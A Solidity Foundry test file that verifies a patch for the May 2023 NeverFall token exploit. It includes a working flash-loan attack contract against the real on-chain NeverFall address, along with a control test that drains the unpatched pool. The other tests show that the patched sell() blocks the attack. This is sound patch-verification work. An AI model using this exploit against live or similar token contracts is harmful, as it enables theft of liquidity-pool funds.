// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NeverFall (May 2023) LP-redemption exploit.
//
// The fix (patch/fix.diff): sell() no longer burns NeverFall's own Pancake LP in an
// amount sized from the pair's live NF reserve. It swaps 85% of the caller's NF
// into the pair with the USDT paid to the seller, and 15% with the USDT paid to
// marketing. The pair cannot send USDT to NeverFall itself (NeverFall is token1).
// The seller gets the AMM price with its price impact, and NeverFall's LP is never
// touched, so pumping NF and then calling sell() cannot redeem other depositors'
// USDT. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/NeverFallToken.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-05-NeverFall_exp -vv

interface INeverFall {
    function buy(uint256 amountU) external returns (uint256);
    function sell(uint256 amount) external returns (uint256);
    function marketingAddress() external view returns (address);
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairMin {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
    function balanceOf(address) external view returns (uint256);
}

interface IRouterMin {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant NEVERFALL = 0x5ABDe8B434133C98c36F4B21476791D95D888bF5;
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant CREATOR = 0x051d6a5f987e4fc53B458eC4f88A104356E6995a;
address constant FLASH = 0x7EFaEf62fDdCCa950418312c6C91Aef321375A00;
address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant PAIR = 0x97a08A9Fb303b4f6F26C5B3C3002EBd0E6417d2c;

/// The DeFiHackLabs attack from test/NeverFall_exp.sol (which runs inline in the
/// test contract), moved into its own contract so it can run against both versions.
contract NeverFallAttacker {
    function run() external {
        IPairMin(FLASH).swap(1_600_000 ether, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        uint256 usdtBalance = IERC20Min(USDT).balanceOf(address(this));
        IERC20Min(USDT).approve(NEVERFALL, type(uint256).max);
        IERC20Min(USDT).approve(ROUTER, type(uint256).max);
        INeverFall(NEVERFALL).buy(200_000 ether);
        _swap(USDT, NEVERFALL, 1_400_000 ether, CREATOR);
        INeverFall(NEVERFALL).sell(75_500_000 ether);
        IERC20Min(USDT).transfer(msg.sender, usdtBalance + usdtBalance * 30 / 10_000);
    }

    function _swap(address tokenFrom, address tokenTo, uint256 amount, address to) internal {
        IERC20Min(tokenFrom).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = tokenFrom;
        path[1] = tokenTo;
        IRouterMin(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, to, block.timestamp
        );
    }
}

contract NeverFallPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x5abde8b434133c98c36f4b21476791d95d888bf5.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 27_863_178 - 1);
        vm.label(NEVERFALL, "NeverFall");
        vm.label(PAIR, "NF/USDT pair");
        vm.label(FLASH, "BUSD/USDT pair");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(NEVERFALL, code);
    }

    function _quoteUsdt(uint256 nf) internal view returns (uint256) {
        address[] memory path = new address[](2);
        path[0] = NEVERFALL;
        path[1] = USDT;
        return IRouterMin(ROUTER).getAmountsOut(nf, path)[1];
    }

    /// Control: the unpatched token burns its LP and pays the attacker (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = IERC20Min(USDT).balanceOf(PAIR);
        uint256 lpBefore = IPairMin(PAIR).balanceOf(NEVERFALL);
        NeverFallAttacker attacker = new NeverFallAttacker();
        attacker.run();
        uint256 profit = IERC20Min(USDT).balanceOf(address(attacker));
        uint256 lpAfter = IPairMin(PAIR).balanceOf(NEVERFALL);
        emit log_named_decimal_uint("vulnerable: attacker USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool USDT lost", poolBefore - IERC20Min(USDT).balanceOf(PAIR), 18);
        emit log_named_decimal_uint("vulnerable: NeverFall LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: NeverFall LP after", lpAfter, 18);
        assertGt(profit, 70_000 ether, "vulnerable sell should profit");
        assertLt(lpAfter, lpBefore / 10, "vulnerable sell burns NeverFall's LP");
    }

    /// The patched contract: the same attack. sell() swaps the NF back into the pair,
    /// which returns less USDT than the 1,600,000 borrowed, so the flash-loan repayment
    /// fails and the whole transaction reverts. NeverFall keeps its LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = IERC20Min(USDT).balanceOf(PAIR);
        uint256 lpBefore = IPairMin(PAIR).balanceOf(NEVERFALL);
        (uint112 r0Before, uint112 r1Before,) = IPairMin(PAIR).getReserves();
        uint256 flashBefore = IERC20Min(USDT).balanceOf(FLASH);

        NeverFallAttacker attacker = new NeverFallAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPairMin(PAIR).getReserves();
        emit log_named_decimal_uint("patched: attacker USDT", IERC20Min(USDT).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: NeverFall LP", IPairMin(PAIR).balanceOf(NEVERFALL), 18);
        assertEq(IERC20Min(USDT).balanceOf(address(attacker)), 0, "attacker gains no USDT");
        assertEq(IPairMin(PAIR).balanceOf(NEVERFALL), lpBefore, "NeverFall keeps its LP");
        assertEq(IERC20Min(USDT).balanceOf(PAIR), poolBefore, "pool USDT untouched");
        assertEq(r0After, r0Before, "pool reserve0 untouched");
        assertEq(r1After, r1Before, "pool reserve1 untouched");
        assertEq(IERC20Min(USDT).balanceOf(FLASH), flashBefore, "flash lender untouched");
    }

    /// The same buy, pump and sell without the flash loan. The swap-through sell returns
    /// less USDT than was spent and does not burn the LP buy() just minted.
    function test_patched_roundTripDoesNotProfit() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        deal(USDT, attacker, 1_600_000 ether);
        uint256 lpBefore = IPairMin(PAIR).balanceOf(NEVERFALL);

        vm.startPrank(attacker);
        IERC20Min(USDT).approve(NEVERFALL, type(uint256).max);
        IERC20Min(USDT).approve(ROUTER, type(uint256).max);
        INeverFall(NEVERFALL).buy(200_000 ether);
        uint256 lpAfterBuy = IPairMin(PAIR).balanceOf(NEVERFALL);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = NEVERFALL;
        IRouterMin(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            1_400_000 ether, 0, path, CREATOR, block.timestamp
        );
        INeverFall(NEVERFALL).sell(75_500_000 ether);
        vm.stopPrank();

        uint256 left = IERC20Min(USDT).balanceOf(attacker);
        emit log_named_decimal_uint("patched round trip: USDT left of 1,600,000", left, 18);
        emit log_named_decimal_uint("patched round trip: LP after buy", lpAfterBuy, 18);
        assertLt(left, 1_600_000 ether, "round trip must not profit");
        assertGt(lpAfterBuy, lpBefore, "buy still mints LP");
        assertEq(IPairMin(PAIR).balanceOf(NEVERFALL), lpAfterBuy, "sell does not burn that LP");
    }

    /// Pumping in a later block still cannot redeem NeverFall's LP. sell() is a swap
    /// either way, so the USDT that comes back is less than the USDT that went in.
    function test_patched_laterBlockSellDoesNotBurnLp() public {
        _applyPatch();
        address attacker = makeAddr("later");
        deal(USDT, attacker, 100_000 ether);
        vm.startPrank(attacker);
        IERC20Min(USDT).approve(NEVERFALL, type(uint256).max);
        IERC20Min(USDT).approve(ROUTER, type(uint256).max);
        uint256 nfBefore = IERC20Min(NEVERFALL).balanceOf(attacker);
        INeverFall(NEVERFALL).buy(20_000 ether);
        // buy()'s return value re-reads the temp address after sweeping it, so it is
        // larger than the NF actually credited. Sell the balance the buyer holds.
        uint256 nf = IERC20Min(NEVERFALL).balanceOf(attacker) - nfBefore;
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = NEVERFALL;
        IRouterMin(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            80_000 ether, 0, path, CREATOR, block.timestamp
        );
        uint256 lpAfterPump = IPairMin(PAIR).balanceOf(NEVERFALL);
        INeverFall(NEVERFALL).sell(nf);
        vm.stopPrank();

        uint256 left = IERC20Min(USDT).balanceOf(attacker);
        emit log_named_decimal_uint("patched later block: USDT left of 100,000", left, 18);
        emit log_named_decimal_uint("patched later block: NF sold", nf, 18);
        assertLt(left, 100_000 ether, "selling after a later-block pump does not profit");
        assertEq(IPairMin(PAIR).balanceOf(NEVERFALL), lpAfterPump, "sell does not burn LP");
    }

    /// An honest buy then sell pays the router's quote for 85% of the credited NF and
    /// leaves the LP minted by buy() on the token contract. Marketing is paid the 15% leg.
    function test_patched_honestSellReturnsUsdt() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(USDT, alice, 10_000 ether);
        uint256 lpBefore = IPairMin(PAIR).balanceOf(NEVERFALL);

        address marketing = INeverFall(NEVERFALL).marketingAddress();
        uint256 marketingBefore = IERC20Min(USDT).balanceOf(marketing);
        vm.startPrank(alice);
        IERC20Min(USDT).approve(NEVERFALL, type(uint256).max);
        uint256 nfBefore = IERC20Min(NEVERFALL).balanceOf(alice);
        INeverFall(NEVERFALL).buy(10_000 ether);
        // buy()'s return value re-reads the temp address after sweeping it, so it is
        // larger than the NF actually credited. Sell the balance the buyer holds.
        uint256 nf = IERC20Min(NEVERFALL).balanceOf(alice) - nfBefore;
        uint256 lpAfterBuy = IPairMin(PAIR).balanceOf(NEVERFALL);
        // sellFee is 85. That share is swapped to the seller; 15% goes to marketing.
        uint256 quoted = _quoteUsdt(nf * 85 / 100);
        uint256 payout = INeverFall(NEVERFALL).sell(nf);
        vm.stopPrank();

        emit log_named_decimal_uint("honest: NF bought", nf, 18);
        emit log_named_decimal_uint("honest: router quote of 85%", quoted, 18);
        emit log_named_decimal_uint("honest: USDT payout", payout, 18);
        assertGt(nf, 0, "buy credits NF");
        assertEq(payout, quoted, "seller receives the pool quote for 85% of the NF");
        assertLt(payout, 10_000 ether, "seller is not paid more than they spent");
        assertEq(IERC20Min(USDT).balanceOf(alice), payout, "payout is alice's USDT");
        assertGt(IERC20Min(USDT).balanceOf(marketing), marketingBefore, "marketing receives the 15% leg");
        assertGt(lpAfterBuy, lpBefore, "buy mints LP to the token");
        assertEq(IPairMin(PAIR).balanceOf(NEVERFALL), lpAfterBuy, "sell leaves that LP in place");
    }
}
